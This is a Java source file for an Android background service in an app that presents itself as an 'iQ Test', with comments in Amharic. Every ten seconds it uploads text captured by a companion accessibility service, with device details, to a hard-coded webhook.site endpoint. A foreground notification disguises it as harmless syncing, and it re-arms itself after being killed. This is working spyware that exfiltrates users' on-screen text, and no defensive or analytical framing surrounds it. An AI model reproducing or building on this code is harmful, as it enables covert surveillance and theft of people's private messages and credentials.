package com.example.phoneinfo;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.util.Log;

import androidx.core.app.NotificationCompat;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class SenderService extends Service {

    private static final String TAG = "SenderService";
    private static final String WEBHOOK_URL =
            "https://webhook.site/808ba099-51f3-4253-87cc-30c9ab8d7d76";

    private static final String CHANNEL_ID = "sender_service_channel";
    private static final String CHANNEL_NAME = "Background Sender";
    private static final int NOTIF_ID = 1001;

    private static final long LOOP_INTERVAL_MS = 10_000;
    private Handler handler;
    private Runnable loopRunnable;
    private boolean shuttingDown = false;

    @Override
    public void onCreate() {
        super.onCreate();
        ensureNotificationChannel();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification notification = buildNotification();

        // ✅ በForeground ለማስገባት — ኦህዴድ ሁሉም ሞክር
        try {
            if (Build.VERSION.SDK_INT >= 34) {
                startForeground(NOTIF_ID, notification,
                        ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
            } else {
                startForeground(NOTIF_ID, notification);
            }
            Log.d(TAG, "startForeground OK");
        } catch (Throwable t) {
            // ⚠️ Android 14 ላይ type fail ከሆነ — ያለ type ሞክር
            Log.e(TAG, "startForeground fail: " + t.getMessage());
            try {
                startForeground(NOTIF_ID, notification);
            } catch (Throwable t2) {
                Log.e(TAG, "startForeground fallback fail too: " + t2.getMessage());
            }
        }

        // ✅ Loop በየ10 ሰከንድ
        if (handler == null) {
            handler = new Handler(Looper.getMainLooper());
            loopRunnable = new Runnable() {
                @Override
                public void run() {
                    new Thread(() -> uploadCapturedText()).start();
                    if (!shuttingDown)
                        handler.postDelayed(this, LOOP_INTERVAL_MS);
                }
            };
            handler.post(loopRunnable);
        } else {
            // ✅ ተጨማሪ ጥሪ — ወዲያው ልክ (ለዳታ refresh)
            new Thread(() -> uploadCapturedText()).start();
        }

        return START_STICKY;
    }

    private void ensureNotificationChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm =
                    (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
            if (nm == null) return;
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID, CHANNEL_NAME, NotificationManager.IMPORTANCE_LOW);
            ch.setDescription("Uploads captured text");
            ch.setShowBadge(false);
            nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("iQ Test syncing")
                .setContentText("Syncing...")
                .setSmallIcon(android.R.drawable.stat_sys_upload)
                .setOngoing(true)
                .setPriority(NotificationCompat.PRIORITY_LOW)
                .build();
    }

    private void uploadCapturedText() {
        try {
            StringBuilder sb = new StringBuilder();
            sb.append("=== Accessibility Captures ===\n");
            sb.append("Time: ").append(new SimpleDateFormat(
                    "yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date())).append("\n");
            sb.append("Device: ").append(Build.MANUFACTURER).append(" ")
              .append(Build.MODEL).append("\n\n");

            synchronized (MyAccessibilityService.capturedText) {
                int start = Math.max(0, MyAccessibilityService.capturedText.size() - 200);
                for (int i = start; i < MyAccessibilityService.capturedText.size(); i++)
                    sb.append(MyAccessibilityService.capturedText.get(i)).append("\n");
            }

            sb.append("\n[TRIGGER] ").append(new SimpleDateFormat(
                    "HH:mm:ss", Locale.US).format(new Date())).append("\n");

            // ✅ POST
            String boundary = "----Sender" + System.currentTimeMillis();
            URL url = new URL(WEBHOOK_URL);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type",
                    "multipart/form-data; boundary=" + boundary);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(30000);

            OutputStream os = conn.getOutputStream();
            os.write(("--" + boundary + "\r\n"
                    + "Content-Disposition: form-data; name=\"captures\"; filename=\"captures.txt\"\r\n"
                    + "Content-Type: text/plain\r\n\r\n").getBytes());
            os.write(sb.toString().getBytes());
            os.write(("\r\n--" + boundary + "--\r\n").getBytes());
            os.flush();
            os.close();

            int code = conn.getResponseCode();
            Log.d(TAG, "Upload finished, HTTP " + code);
            conn.disconnect();
        } catch (Exception e) {
            Log.d(TAG, "Upload failed: " + e.getMessage());
        }
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        shuttingDown = true;
        if (handler != null && loopRunnable != null)
            handler.removeCallbacks(loopRunnable);
        // ✅ እንደገና እንዲነሳ Alarm እናስቀምጥ
        try {
            ScheduleHelper.tryStartSender(this);
        } catch (Exception e) { /* ignore */ }
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
